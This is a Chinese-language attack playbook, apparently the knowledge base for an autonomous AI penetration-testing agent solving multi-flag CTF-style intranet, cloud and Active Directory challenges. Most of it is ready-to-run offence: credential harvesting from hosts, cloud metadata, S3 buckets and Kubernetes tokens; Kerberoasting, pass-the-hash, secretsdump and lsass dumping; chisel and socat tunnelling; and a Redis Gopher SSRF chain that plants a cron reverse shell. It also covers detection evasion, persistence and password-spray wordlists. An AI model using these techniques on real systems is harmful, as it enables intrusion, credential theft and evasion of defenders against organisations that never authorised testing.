# 内网横向、云与源码审计手册（cloud_lateral_source）

本手册供 `search_docs` 按需检索，覆盖源码审计快速定位入口与危险函数链、容器/云元数据/横向服务鉴权与常见配置缺陷排查顺序。每条自成一段，可直接执行。

## 源码审计入口与 Sink 检索（source audit sinks）
路由/入口检索（`code_inspect search` regex）：`@app\.route|@router\.|app\.(get|post|put|delete)|router\.(get|post)|urlpatterns|Route\("`；鉴权链检索：`middleware|login_required|is_authenticated|require_|jwt|session|authorization|permission`。危险 Sink 正则库：命令执行 `os\.system|subprocess\.|Popen|shell_exec|system\(|exec\(|Runtime\.getRuntime|child_process`；反序列化/模板 `pickle\.loads|yaml\.load\(|unserialize\(|ObjectInputStream|render_template_string|Template\(|ejs\.render`；SQL 拼接 `SELECT.*%s|execute\(.*\+|\.format\(.*SELECT|f["']SELECT|\.raw\(`；文件读写包含 `open\(|file_get_contents|readFile|include\s*\(|require\s*\(`；SSRF/转发 `requests\.(get|post|request)|httpx\.|urllib\.|axios\.|fetch\(`。命中 Sink 用 `read_lines` 看 ±60 行确认用户可控性与过滤，再用 `python_exec` 本地复现 PoC 实证后才记 verified fact。

## 主机足迹与凭证复用矩阵（host footprint credentials）
首轮信息收集：`id; hostname; ip addr; ip route; cat /etc/hosts; ss -tlnp 2>/dev/null || netstat -tlnp; ps aux; env; sudo -l; crontab -l`。凭证挖掘 `code_inspect search` 正则 `password|passwd|secret|token|api_key|AKIA|BEGIN RSA|PRIVATE KEY`，核查 `.ssh/`、`/opt`、`/var/www`、`/app`、环境变量与 `.bash_history`；每条凭证带出处记 `fact`。内网扫描用 `python_exec` 套接字扫候选端口（22/80/443/3306/5432/6379/8080/9200），凭证 × 服务逐一复测（同密码跨主机是常态）。

## SSH 跳板与权限提升（ssh pivot privilege escalation）
SSH 跳板必须防挂死：`ssh -i <key> -o StrictHostKeyChecking=no -o BatchMode=yes -o ConnectTimeout=5 <user>@<host> '<cmd>'`（BatchMode 禁交互、ConnectTimeout 5s）；查 `authorized_keys` 加钥，每跳 `sudo -l`。批量/脚本化 SSH 复测（多主机×多凭据矩阵）已装 `paramiko`：`python_exec` `import paramiko; paramiko.SSHClient(); client.set_missing_host_key_policy(paramiko.AutoAddPolicy()); client.connect(<host>, username=, password=, timeout=5)` 后 `exec_command`（显式超时收 stdout，异常即凭据/主机不通）；ssh CLI 仍是首选单跳通道。Linux 提权检查顺序：`sudo -l`（GTFOBins 可利用命令）→ SUID/SGID（`find / -perm -4000 -type f 2>/dev/null`）→ `getcap -r / 2>/dev/null` → 可写 cron/systemd（`/etc/crontab`、`/etc/cron.d/*`）→ 容器逃逸信号（`/var/run/docker.sock`、`/.dockerenv`、特权 `CapEff`、宿主机挂载）→ 内核 CVE 对 `uname -r`。

## 云元数据与 IAM 枚举（cloud metadata IMDSv1 IMDSv2）
AWS/通用 IMDSv1：`curl -s --max-time 3 http://169.254.169.254/latest/meta-data/iam/security-credentials/`；IMDSv2：先 `PUT /latest/api/token` 带 `X-aws-ec2-metadata-token-ttl-seconds: 21600`，再携 `X-aws-ec2-metadata-token` 访问 `/latest/meta-data/`。GCP：`curl -s -H "Metadata-Flavor: Google" http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token`。云 CLI（`aws`/`gcloud`/`az`）：**镜像未装 aws CLI 二进制，勿调 `aws` 命令；已装 boto3**——凭据验活/列桶/枚举用 `python_exec`：`import boto3; boto3.Session(aws_access_key_id=<AK>, aws_secret_access_key=<SK>).client("s3").list_buckets()`（staging 权限异常即 AKI 无效）。对象级收割闭环：`list_objects_v2(Bucket=<桶>, Prefix=<前缀>)` 用 `['KeyCount']`/`NextContinuationToken` 分页翻尽，再 `get_object(Bucket=<桶>, Key=<关键对象>)['Body'].read()` 读备份/导出/Flag 类对象；收 `AccessDenied`（403）≠凭据无效——可能是桶/对象级策略，换前缀/换桶继续枚举，仅 `InvalidAccessKeyId` 判 AKI 无效；手签 SigV4（脚本见 web_patterns.md S3 节）保留为对照；`curl` IMDS 接口同样可用。出网先用 `callback_listener` 验证（start → `curl http://<回调>` → poll）再考虑反弹。

## Kubernetes 与容器横向（k8s serviceaccount）
Pod 内部：`env | grep KUBERNETES`，读 `/var/run/secrets/kubernetes.io/serviceaccount/token` 与 `namespace`；验证权限边界：`curl -sk -H "Authorization: Bearer $TOKEN" https://$KUBERNETES_SERVICE_HOST:$KUBERNETES_SERVICE_PORT/api/v1/namespaces/$NS/secrets`；控制面可达再逐步枚举 secrets/pods/exec。容器逃逸优先级：docker.sock 挂载 → 特权容器 → 宿主机目录挂载。

## Active Directory 域渗透与凭据链（AD pentest GPP SMB LDAP Kerberos）
适用场景：目标只见 88/135/139/389/445（无 Web 端口），按以下顺序非交互推进，所有命令经 `bash_exec` 执行并显式 `timeout_sec<=120`（工具硬上限 120s，超时即整组杀进程，勿用交互式工具）。
① 匿名/空会话枚举：`smbclient -L //<ip>/ -N`（匿名列共享，SYSVOL/NETLOGON 存在即域控信号）；`rpcclient -U "" -N <ip> -c "enumdomusers; enumprivs; querydominfo"`（列域用户/权限）；`ldapsearch -x -H ldap://<ip> -s base -b "" namingContexts defaultNamingContext`（rootDSE 拿域名与命名上下文）；再 `ldapsearch -x -H ldap://<ip> -b "DC=x,DC=y" "(objectClass=person)" sAMAccountName memberOf` 匿名拉用户列表存 users.txt。
② SYSVOL GPP 解密：`smbclient //<ip>/SYSVOL -N -c 'prompt off;recurse;ls'` 找 Groups.xml 等，`get` 下载后 `grep -o 'cpassword="[^"]*"'`；解密统一用镜像预装的 impacket（pip 安装 `impacket>=0.12`，console_scripts 入口一律 `impacket-` 前缀）：对下载的 Groups.xml 跑 `impacket-Get-GPPPassword LOCAL -xmlfile Groups.xml`，或带凭据 `impacket-Get-GPPPassword <domain>/<user>:<pass>@<dc_ip>` 直拉域控；备选 `python_exec` + `pycryptodome` 手动解密 cpassword——AES 公钥公开已知，CBC+去 padding 即得明文。
③ AS-REP Roast（无预认证）：`impacket-GetNPUsers <domain>/ -usersfile users.txt -no-pass -dc-ip <ip>`（-no-pass 强制非交互）；命中输出 `$krb5asrep$...` 后：镜像内无 john/hashcat，如需轻量试探用 `python_exec` 写本地校验脚本（impacket Kerberos/HMAC-MD5 实现，对内网已搜候选短列表/常见弱口令比对，脚本内明令 ≤2000 次上限）；否则立即转向免爆破路径（GPP/LDAP 枚举/SYSVOL 文件/委派信息）。
④ Kerberoasting：`impacket-GetUserSPNs <domain>/<user>:<pass> -request -dc-ip <ip>`（用②③所得凭据），输出 `krb5tgs` 票据同样不引 john/hashcat，按③的 `python_exec` ≤2000 次校验脚本或免爆破替代路径处理。
⑤ 哈希传递与控域收割：`impacket-smbclient <domain>/<user>@<ip> -hashes :<NT>` 先验证（注意与 apt 装的 Samba `smbclient` 区分，impacket 入口一律 `impacket-` 前缀）；`impacket-psexec <domain>/<user>@<dc_ip> -hashes :<NT>`（SYSTEM shell 非交互单条命令式执行 `type C:\\Users\\Administrator\\Desktop\\flag.txt` 等）；`impacket-wmiexec` 同参替代；`impacket-secretsdump <domain>/<user>@<dc_ip> -hashes :<NT>` 直拉 SAM/NTDS.dit/DCSync 全域哈希。
⑥ 多 Flag 联动：任一步拿到 hash/明文立即 `impacket-secretsdump` 横向拉全库哈希 → `impacket-psexec`/`impacket-wmiexec` 逐台打 `type flag*` 收割；每收一 Flag 调 `query_ledger(section="flags")` 防重复提交，凭证与出处记 `fact`。

## 多层内网隧道与嵌套 SSRF（multi-hop pivot chisel proxychains SSRF）
① 三层内网 chisel 反向 SOCKS5：跳板 A（可达攻击侧）`chisel server -p 8000 --reverse`；A 上建二级跳板连内网 B：`chisel client B:8000 R:socks`；B 连 C 同式 `R:socks`，得到多级 socks 入口后 `proxychains4 -q <cmd>` 套内网目标（先 `echo 'socks5 127.0.0.1 1080' >/etc/proxychains.conf` 校对端口；chisel 必须加 `--reverse`/后台 `&` 并在命令内 `timeout 20 ... & sleep 2; ss -tlnp | grep 1080` 自证端口起来，防 bash_exec 120s 挂死）。
② socat 端口转发：`socat TCP-LISTEN:8081,fork,reuseaddr TCP:<内网ip>:8080 &`（fork 支持并发，注意放后台）；双跳串联即多级转发；验证 `curl -s --max-time 3 http://127.0.0.1:8081`。
③ 嵌套 SSRF 穿透内网未授权服务：逐跳实证——`http_client` 或 `curl -s -g "http://外网入口/?url=http://<内网ip>:<port>/"` 一跳，回显 302/报错差异定位存活端口；再 `?url=http://<内网ip>:6379/` 打 Redis 未授权：Gopher 二段 URL 编码 `gopher://<ip>:6379/_<redis命令 CRLF 编码>` 写 `config set dir /var/spool/cron;config set dbfilename root;set x "\n* * * * * bash -i >& ..."→save`（反弹回已有隧道出口）；FastCGI 9000 用 Gopher 拼 `FCGI` 破帧执行 `system('cat /flag')`；内网 API 先 GET swagger/`/docs` 探端点再逐个 GET。`batch_probe fuzz_payloads` 不支持 raw socket/gopher 二进制流，此类构造一律 `python_exec` 裸 socket（`s.sendall(gopher_payload)`、`recv(4096)` 判 `+OK`/`+PONG`）并显式 `timeout_sec<=120`。

## 内网/AD 多 Flag 推进检查点（pivot checkpoint lsass ntds gpp delegation）
拿下一台宿主机/首个服务 Flag 后，立即按固定顺序推进而非空转：① 凭据直取（`impacket-secretsdump` 拉 SAM/NTDS.dit，Windows 用 `procdump`/`comsvcs MiniDump` 抓 lsass，`grep -r -i "pass\|pwd\|secret"`）→ ② 配置与历史（`.bash_history`、`web.config`、`application.properties`、GPP `Groups.xml`、K8s sa token）→ ③ 本地数据库（**镜像无 mysql/psql 客户端 CLI 二进制，禁止调 `mysql`/`psql` 命令；Python 库已装**——MySQL：`import pymysql; pymysql.connect(host=<ip>, user=, password=, database=, connect_timeout=5)` 直查拉库表数据（连接参数从 `my.cnf`/`.env`/配置文件挖出）；Postgres：`import psycopg2; psycopg2.connect("host=<ip> user= password= dbname=", connect_timeout=5)` 同法；`sqlite3` CLI 已装可用 `.dump`；socket 原生协议法保留为库不可用时的备选）→ ④ 域内委派/GPP 凭据 → 用新凭据对下一跳与 DC 复测（同密码跨主机是常态）。每步落 `fact`，每收一 Flag `query_ledger(section="flags")` 比对防重复提交；同机三步无新凭据即记 `rule_out` 本机打法，转向下一 TargetNode，严禁在单台已拿 Flag 机器上空转。

## 防御规避与多 Flag 推进（evasion multi flag payload encoding anti detection）
规避：`python_exec` 循环加 `sleep` 降噪、小批量乱序；payload URL/base64/hex 编码、命令拆写（`l\s -la`）；只用现场工具（curl/python3/ssh）少上传；持久化仅限范围内（authorized_keys/cron）。多 Flag：每个已破主机/服务/云凭据立独立 `TargetNode`，拿旗标 `exploited` 后立即从新发现凭据推导下一跳；节点几轮攻不下 `rule_out` 当前打法换角度，先走别的回头再战。

## B-* 后半段推进纪律（post first two flags inventory stage1.py pivot.sh no idle）
多阶段多 Flag 题拿到前 2 个 Flag 后**先系统清点再打后段**，四件套逐项写入黑板 `fact`：① 已控节点清单（IP/凭据/shell 类型/exploited 状态）；② 内网拓扑：`ip addr; ip route; cat /proc/net/arp`（ARP 存活）+ `python_exec` socket 扫相邻 /24 候选端口（22/80/445/3389/8080），逐段记网段/路由/存活主机；③ 凭据复用矩阵：`凭据 | 来源 | 能开哪个门（ssh/smb/winrm/mssql/3306/web-console）`，对每个新门逐格复测，同密码跨主机是常态；④ 隧道与跳板状态（哪级 socks 在听、由谁托管）。**每阶段复现脚本落 `solve_scripts/`，命名 `stage1.py/stage2.py...`（第 N 阶段前置复现脚本）+ `pivot.sh`（隧道/转发幂等），容器重建后按序一键跑齐 stage 脚本即恢复前置权限，直接打 Flag 3-6，不重新从零探测**。严禁在已拿 Flag 节点空转：该节点只做两件事——提取新凭据/发现新网段，然后立即转下一 TargetNode。

## 多阶段状态持续管理与幂等恢复（state persistence topology table credential scope TTL solve_scripts idempotent）
多阶段/横向多 Flag 题防状态丢失三件套，全部落黑板 `fact` 与 `solve_scripts/`：① **拓扑/服务表**——按 `主机IP | 端口 | 服务指纹 | 已试打法 | 状态(open/exploited/dead)` 一行一节点维护，新扫描结果先合并入表再选目标，避免重复扫；② **凭据作用域表**——`凭据 | 来源主机 | 可用范围（winrm/psexec/mssql/ssh/sudo）`，新凭据到手即对其余主机逐格复测（同密码跨主机是常态），打过打不开的格子记 `rule_out` 不再重试；③ **幂等恢复剧本**——每建一条隧道/转发就同步写入 `solve_scripts/pivot.sh`（写法幂等：`ss -tlnp | grep -q :1080 || chisel server -p 8000 --reverse &` 这类先查后启），容器 TTL 重置后按剧本顺序执行恢复隧道→重放枚举→核对 `query_ledger(section="flags")`，**只补未完成的节点，已 `exploited` 且 Flag 已交的不重做**；重启后服务端口可能变化，恢复前先 `python_exec` 快速 ping 端口存活再继续。

## 有界命令纪律与多阶段推进优先级（bounded command timeout config-first checklist no blind brute）
**有界命令纪律**：每条探测/验证命令显式超时——`bash_exec` 命令统一包一层 `timeout 100 <cmd>`（≤ 工具硬上限 120s、留 20s 余量收输出），`curl` 一律 `--max-time 10`、socket 一律 `timeout 5`；**禁多分钟无边界后台字典爆破**（如 `hydra` 裸跑/无上限 wordlist 循环——镜像也无此工具）；**禁连续 `sleep 30~105` 轮询进度文件**（每轮 sleep 白耗一步预算）。后台任务只允许带终止条件写法：`timeout 110 chisel server -p 8000 --reverse > /tmp/cs.log 2>&1 &`，随后同轮 `sleep 2; ss -tlnp | grep -q :8000 && echo UP || echo DOWN` 自证；要停就 `kill %j` 或 `pkill -f 'chisel server'`；长流程用检查点文件判断：`[ -f /tmp/done.marker ] && cat /tmp/done.marker || timeout 100 python3 /tmp/worker.py`，worker 内部自带 `deadline=time.time()+90` 收敛，不许靠外层干等。
**配置与逻辑面优先清单**（小规模精准验证优先于大规模盲猜，每面 2~3 步无新证据即 `rule_out` 换下一面或上报督导，禁同一攻击面死磕）：① 服务身份（banner/版本/默认页）；② 默认配置与默认凭据（框架默认口、未改路径 `/admin`、`swagger`）；③ 公开存储/备份/配置文件（`.env`、`.git/`、`*.bak`、S3 桶、`/var/backups`）；④ 接口鉴权逻辑（源码 middleware/JWT/签名校验，按 web_patterns「自定义 Header 签名」节推理优先）；⑤ 凭据复用矩阵（同密码跨主机逐格复测）。仅在 ①~⑤ 全部落空且拿到可暴破 oracle 时才允许 ≤2000 次短列表脚本化爆破。
**`gen > 1`/TTL 重建存活复核**：触发信号——收到容器重建/重置通知，或隧道探针连续返回 `000`/connection refused/timeout。复核顺序：① 1 步复核入口（`curl --max-time 10 -o /dev/null -w '%{http_code}' http://<入口host>:<port>/`，2 次均非 200/302 即判代际失效）；② 隧道连通性：`curl --max-time 10 -x socks5h://127.0.0.1:1080 http://<内网探针>/` 确认 socks 链是否活；③ 内网实际存活地址：`ip route; cat /proc/net/arp; nmap -sn <旧子网前缀>.0/24 --max-retries 1`（`-sn` 用 `-Pn` 缺失时以 ARP 表兜底）。**判定旧子网（易变私网段，如 172.16.0.0/12 子网；172.18.0.x 为示例值，非固定常量）代际废弃后，立即 `pkill -f` 清掉所有指向旧地址段的残留后台任务（chisel/socat/扫描 worker），并在黑板记 `fact: gen>1 旧网段废弃`，再按 STATE.md 重放推进；把旧 IP 当存活目标继续打是 P0 浪费步数行为。**

## solve_scripts/STATE.md 结构化记录规范（STATE.md gen replay persistent credentials not volatile ip）
多阶段题动手即建 `solve_scripts/STATE.md`，五段固定结构，每次代际/跳板/凭据变化后立即更新：① **逻辑节点角色**：`entry / pivot_1 / internal_oa / internal_db / dc`（按角色记录，不按瞬时 IP）；② **当前代际观察地址**：每条地址标注 `gen` 代数（如 `gen2: <易变私网段内 IP>（示例值，非固定常量）`），重建后旧 gen 全部标 `stale`；③ **已验证凭据/令牌**：`凭据 | 来源 | 适用面（ssh/smb/mssql/web-token）`——凭据是跨代稳定资产，TTL 重建后直接复用；④ **已拿 Flag 槽位与缺失项**：`flag1: submitted / flag2: submitted / flag3: 缺，前置=internal_oa RCE`；⑤ **最小重放脚本顺序与参数**：`1) pivot.sh  2) stage2.py --target <当前gen地址>  3) stage3.py --token <TOKEN>`，参数全部显式列出。**铁律：严禁把临时内网 IP（易变私网段，如 172.16.0.0/12 子网；172.18.0.x 为示例值，非固定常量）写死为跨代常量**——易变地址只进②并标注 gen，静态凭据/工具参数进③⑤；脚本一律吃 `--target`/环境变量参数而非内嵌 IP。模板：
```markdown
# STATE.md
## 1. Nodes: entry(gen1 web@<入口>) | pivot_1(gen2 <pivothost>) | internal_oa(gen2 stale->gen3 <ip>)
## 2. Observed: gen3 subnet 172.18.x（重建后以 ip route/ARP 实测为准）
## 3. Creds: db_user:<PWD_A> from /app/.env -> mysql3306+ssh 复用; web_token:<TOKEN> (admin)
## 4. Flags: flag1 sub / flag2 sub / flag3 missing <- internal_oa /admin/export SSRF
## 5. Replay: bash solve_scripts/pivot.sh && python3 solve_scripts/stage2.py --target $TARGET --token $TOKEN
```
**manifest.json 实际 Schema（manifest schema python_exec rebuild entries replay_order integer auto detect）**：`solve_scripts/manifest.json` 由 `python_exec` 每次执行后自动重建（`python_tool.py` 的 `_update_solve_scripts_manifest`，扫描 `*.py`/`*.sh` 原子写回），**顶层固定仅四字段**：`challenge_id` / `updated_utc` / `scripts`（脚本文件名列表）/ `entries`——不存在顶层 `replay_order`/`target_url_arg`。每个 `entries[]` 条目为 `{"name": <文件名>, "replay_order": <整数序号>, "target_url_arg": <str>}`：`replay_order` 是**整数序号**（重放顺序靠它表达），`target_url_arg` 为**按脚本源码自动探测**的目标参数名——按 `--base-url`→`--target`→`--url` 优先级匹配，否则 `.py` 取 `sys.argv[1]`、`.sh` 取 `$1`，探测不到为空串。**勿手改顶层字段**：每次 execute 从零重建 payload，手写的顶层字段会被静默抹掉；要固定重放顺序，只改（或首建前预置）`entries[].replay_order` 整数——重建时读取旧 manifest 的 `entries[].replay_order` 原样保留，新脚本默认取按文件名排序的位次序号，可能与保留的旧 replay_order 重复或插前；需固定重放顺序时请显式预置 entries[].replay_order。容器重建后重放即按 `entries[].replay_order` 升序、以各条目自身 `target_url_arg` 注入当前 gen 地址执行。

## 内网端口指纹与服务路由（port fingerprint winrm 5985 rdp 3389 mssql 1433 mysql 3306 redis 6379 8443 tomcat）
内网扫到端口先按指纹定打法再动手，全部非交互短超时（curl/`python_exec` socket `--max-time 5`）。5985 WinRM：`python_exec` 验证头 `POST /wsman` SOAP 返回 `w:MustUnderstand` 或空 → impacket 无 winrm 时，`crackmapexec`/`xfreerdp` 均未装镜像、勿尝试，WinRM 直接走凭据记录待 AD 节复测；3389 RDP：Banner `\x03\x00\x00\x0b\x06\xd0\x00\x00\x124\x00`（socket recv 首 9 字节）→ `xfreerdp` 未装镜像、勿尝试，只走凭证复用路线（`impacket` 系不覆盖 RDP）。1433 MSSQL：socket 发 `\x12\x01\x00\x34\x00\x00\x00\x00\x00\x00\x01\x00\x00\x00` 探针收回应即 MSSQL → `impacket-mssqlclient "sa:<pass>@<ip>"`（凭据来自配置挖掘）；3306 MySQL：握手 banner 在第 2 字节起（首字节为协议版本 `0x0a`），随后读出 version 字符串 `5.7.x`/`8.0.x`（`nc <ip> 3306` 或 `python_exec` socket 读首包 banner）→ **镜像无 mysql 客户端 CLI 二进制，禁止调 `mysql -h`；已装 `pymysql`**：`python_exec` `import pymysql; pymysql.connect(host=<ip>, user=<u>, password=<p>, connect_timeout=5, read_timeout=5)` 弱口令短列表探测（≤2000 次），命中后 `cursor.execute("SHOW DATABASES")`/`SELECT ...` 拉数据，或把凭据记 `fact` 交上层服务/其他跳复用；socket 原生协议构造法保留为备选。6379 Redis：`PING`→`+PONG` 未授权即打 Gopher 链（见嵌套 SSRF 节）；已装 python `redis` 库——`python_exec` `import redis; redis.Redis(<ip>, 6379, socket_timeout=3).ping()` 同法判定，收 `AuthenticationError`/`NOAUTH` 则从配置挖 `requirepass`。8443 Tomcat/管理面：`curl -sk https://ip:8443` 看 `Apache Tomcat` 页面 → 按 cve_advisories Tomcat 节打 manager 弱口令或部署；8443 也常见 WAF/面板（`/api`）。445/88/389/135 走 AD 节流程；本节所有命中均登记 `TargetNode` 并记录指纹 byte/报错原文为 `fact`。

## 默认凭据与弱口令短词表（default credentials weak password wordlist spray lockout）
- **触发信号**：拿到登录面（Web 控制台/SSH/SMB/MySQL/中间件管理端口）且配置挖掘（`.env`/GPP `Groups.xml`/`authorized_keys`/源码/配置文件，见「主机足迹」与「内网/AD 多 Flag 推进检查点」节）未出凭据；或 AS-REP/Kerberoast 票据需本地弱口令比对。**前置优先**：真实用户清单先于通用词表——`ldapsearch -x -H ldap://<ip> -b "DC=x,DC=y" "(objectClass=person)" sAMAccountName` 或 `rpcclient -U "" -N <ip> -c enumdomusers` 匿名拉用户表，与 `USERNAMES` 取交集后再喷（真实用户名命中率高一个量级）；产品名/版本先按「内网服务身份识别启发式」节确定再取对应出厂凭据。
- **词表**（通用出厂/安装默认值，全参数化非真实靶机凭据；`python_exec` 直接消费，总计约 175 条 ≤200）：
```python
DEFAULT_CREDS = {
    "tomcat": ["tomcat:s3cret", "admin:admin", "tomcat:tomcat", "manager:manager", "role1:role1"],
    "jenkins": ["jenkins:jenkins", "admin:admin"],
    "weblogic": ["weblogic:welcome1", "weblogic:weblogic", "admin:welcome1"],
    "glassfish": ["admin:adminadmin"], "jboss/wildfly": ["admin:admin"],
    "nacos": ["nacos:nacos"], "druid-console": ["druid:druid", "admin:admin"],
    "harbor": ["admin:Harbor12345"], "minio": ["minioadmin:minioadmin"],
    "grafana": ["admin:admin"], "zabbix": ["Admin:zabbix"], "nexus": ["admin:admin123"],
    "solr": ["solr:SolrRocks"], "rabbitmq-mgmt": ["guest:guest"],
    "mongodb": ["root:root", "admin:admin", "mongoadmin:mongoadmin"],
    "elasticsearch": ["elastic:changeme"], "neo4j": ["neo4j:neo4j"],
    "clickhouse": ["default:"], "gitlab": ["root:password"],
    "geoserver": ["admin:geoserver"], "activemq": ["admin:admin"], "websphere": ["wasadmin:wasadmin"],
}
USERNAMES = ["root", "admin", "administrator", "admin1", "test", "test01", "guest", "service",
    "sysadmin", "operator", "deploy", "dev", "developer", "devops", "qa", "stage", "staging",
    "prod", "backup", "monitor", "app", "api", "web", "www", "ftp", "svn", "git", "gitlab",
    "ci", "jenkins", "tomcat", "java", "jboss", "weblogic", "glassfish", "manager", "oracle",
    "mysql", "postgres", "sa", "dbadmin", "mongo", "redis", "elastic", "kibana", "nacos",
    "harbor", "minioadmin", "registry", "grafana", "prometheus", "zabbix", "ubuntu", "centos",
    "ec2-user", "azureuser", "docker", "hadoop", "hive", "spark", "airflow", "superadmin",
    "supervisor", "system", "user", "user01"]
WEAK_PASSWORDS = ["", "password", "123456", "123456789", "12345678", "1234567890", "1234567",
    "admin", "admin123", "Admin123", "Admin@123", "root", "toor", "P@ssw0rd", "P@ssword1",
    "Passw0rd", "Password1", "Password123", "password123", "passwd", "123123", "121212",
    "112233", "123321", "111111", "000000", "666666", "888888", "654321", "1qaz2wsx",
    "1q2w3e4r", "qazwsx", "qwe123", "123qwe", "abc123", "abcd1234", "a123456", "Aa123456",
    "qwerty", "test", "test123", "guest", "welcome", "welcome1", "monkey", "dragon", "letmein",
    "secret", "changeme", "default", "master", "iloveyou", "trustno1", "admin@123",
    "mysql", "postgres", "oracle", "sa", "tomcat", "jenkins", "redis", "mongo"]
```
- **消费方式**：产品控制台先按指纹定产品，逐对试 `DEFAULT_CREDS[<产品>]`（Web 面 `curl --max-time 5`/`http_client`；SSH `paramiko connect(timeout=5)`；SMB `smbclient //<ip>/NETLOGON -U '<u>%<p>' -c 'ls'`，失败报 `NT_STATUS_LOGON_FAILURE`；MySQL 走 pymysql 见「内网端口指纹」节）。喷洒 = 真实用户交集 × `WEAK_PASSWORDS`，`python_exec` 脚本内显式 `if attempts > 2000: break` 硬上限；词表按上列顺序即优先级（高频在前），交集用户多时先喷前 20 个口令再降级。
- **成功 oracle**（按面）：Web 控制台返回 200 管理页（与 401/302 失败基线有状态码或长度差异）；SSH `exec_command('id')` 收 stdout；SMB 收到共享列表；`pymysql.connect` 后 `SELECT 1` 成功；AS-REP/Kerberoast 票据比对命中即得明文口令。命中立即记 `fact`（凭据|来源|适用面）并入「状态持续管理」凭据作用域表逐格复测。
- **喷洒纪律与停损（B-02/B-03）**：① **先 oracle 后喷洒**——未建立「失败 vs 成功」响应基线差异前禁止字典尝试；② 总量 ≤2000 次，每批 ≤10 次停 10s 降噪；③ 锁定防护——收到任何锁定信号（`NT_STATUS_ACCOUNT_LOCKED_OUT`/`account is locked`/`too many attempts`/`429`）立即全局面停喷该用户并转非爆破路径（配置/备份/导出文件，见 web_patterns「默认配置与备份导出文件路径矩阵」节）；④ 同一凭据两次失败换用户/换攻击面，不在同一格死磕；⑤ 全词表打完无命中即 `rule_out` 该登录面，禁扩表重试。

## 内网服务身份识别启发式（service identification banner error page port heuristic default console）
- **触发信号**：内网扫到开放端口但 `nmap -sV -Pn --open -p <port> <ip>` 版本未知/探测被降级，或应用端口（80/443/8000~9000 段/4848/7001/8848 等）需定产品后才能选打法；全部非交互短超时（`curl --max-time 5`、socket `timeout 5`）。
- **启发式三源**（每源 1~2 步收敛）：① **banner**：`curl -skI http(s)://<ip>:<port>/` 看 `Server`/`X-Powered-By`/`Set-Cookie`（`rememberMe=deleteMe`=Shiro、`/manager/html` 401=Tomcat）；非 HTTP 端口 `python_exec` 裸 socket `recv(256)` 比对协议指纹（MySQL 首包/`SSH-2.0-`/SMB NTLMSSP/Redis `+PONG`）。② **错误页**：请求不存在路径看 404/500——`Apache Tomcat/<版本>`、`Whitelabel Error Page`=Spring Boot、Nginx/Apache 默认页。③ **端口组合**：7001→WebLogic、4848→GlassFish、8080/8443→Tomcat/JBoss/泛 Java 中间件、8848→Nacos、15672→RabbitMQ 管理台、9200/5601→ES/Kibana、2375/2376→Docker API、10250→kubelet、9001→supervisord、1433/3306/5432/6379 按数据库节（见「内网端口指纹」）。
- **定产品 → 默认配置面路径**：Tomcat `/manager/html`；JBoss `/jmx-console/`；WebLogic `/console`；Nacos `/nacos/v1/console/`；Druid `/druid/index.html`；Spring `/actuator/env|heapdump|mappings`；Docker API `curl http://<ip>:2375/version`；kubelet `curl -k https://<ip>:10250/pods`。命中后顺序：产品+版本先 `search_docs(query="cve_advisories <产品> <版本>", mode="advisory")` 匹配已知利用 → 控制台按「默认凭据与弱口令短词表」节喷出厂凭据 → 登记 `TargetNode` 并记指纹原文（banner/错误页节选）为 `fact`。
- **成功 oracle**：配置面路径返回 200/401（区别于软 404 基线）= 存在可打攻击面。**失败停损**：三源 2 步内定不了产品 → 该端口记 `fact`（保留 banner 原文）暂挂换下一端口；同一端口 3 次探测无新信息即 `rule_out`，禁对未知服务盲发漏洞利用与凭据喷洒。

## 跨槽隔离与 R-1 阻断处置（cross_challenge_ip_blocked cross slot isolation stale_paths switch surface）
- **触发信号**：`error="cross_challenge_ip_blocked"` 或 summary 含 `[BLOCKED: 该地址属于其他并行题目槽位，严禁跨题探测]`。**动作**：立即放弃该目标地址，回核本题下发入口与 STATE.md 拓扑（只打本题槽位下发的地址与实证可达的本题内网角色）——最小复核探针：`ip route`、`cat /proc/net/arp`、`nmap -sn <本机网段前缀>.0/24 --max-retries 1`、`curl --max-time 10 <入口>`（复核顺序详见「有界命令纪律」节 gen>1 恢复链）；**严禁**重写地址/加代理改写/批量探测等任何绕过隔离的手段——隔离是硬边界，绕过即违禁。**判定**：可达性结论只来自本题入口与本机路由实测（`ip route`/ARP/端口探针），不含任何其他题槽地址。**止损**：命中字面后 0 步犹豫，直接换本题下一攻击面。
- **多 worker 随机验证码/高失败率**：同一认证面连续尝试无新增 `evidence_refs`、Flag、`host_role`、`found_credential` → 把该路径写入黑板 `stale_paths`（含失败理由与试过的参数），立即切非爆破面：默认配置与默认凭据、备份/导出文件（`.bak`/`.env`/`.git`/导出接口）、接口鉴权逻辑（源码 middleware/JWT/签名）、同网段其他主机凭据复用、代码审计、文件读取（`/proc/self/environ`/路径穿越）。同一攻击面 2~3 步无新证据即 `rule_out` 换面，死磕即浪费。

## R-3 睡眠轮询阻断处置（sleep_poll_loop_blocked background kill pkill kill %j）
- **触发信号**：`error="sleep_poll_loop_blocked"` 或 summary 含 `[BLOCKED: 检测到重复长 sleep 轮询空等] 请立即核查当前代际目标存活、终止旧后台任务并切换到非爆破/配置/代码面路径`。
- **动作（同轮执行）**：① 终止残留后台轮询——`kill %j`（最近后台 job）或精确进程名：`pkill -f 'chisel server'`、`pkill -f 'socat TCP-LISTEN'`、`pkill -f '/tmp/worker.py'`、`pkill -f 'nmap'`（pkill 模式不要含 `bash` 以免误杀自身）；② 1 步核查当前代际目标存活（`curl --max-time 10 -o /dev/null -w '%{http_code}' http://<入口>/`）；③ 切非爆破/配置/代码面路径（见「跨槽隔离与 R-1 阻断处置」第二段的清单）。
- **判定与止损**：连续 2 轮长 sleep 轮询即视为命中风险，不等 BLOCKED 字面就自停；长流程一律改检查点文件（`[ -f /tmp/done.marker ] && cat /tmp/done.marker || timeout 100 python3 /tmp/worker.py`）或 `deadline=time.time()+90` 内收敛；终止后台后 2~3 步无新证据即 `rule_out` 上报督导。

## R-6 代际恢复与 pivot_edges（generation change warning update_blackboard pivot_edges gen roles）
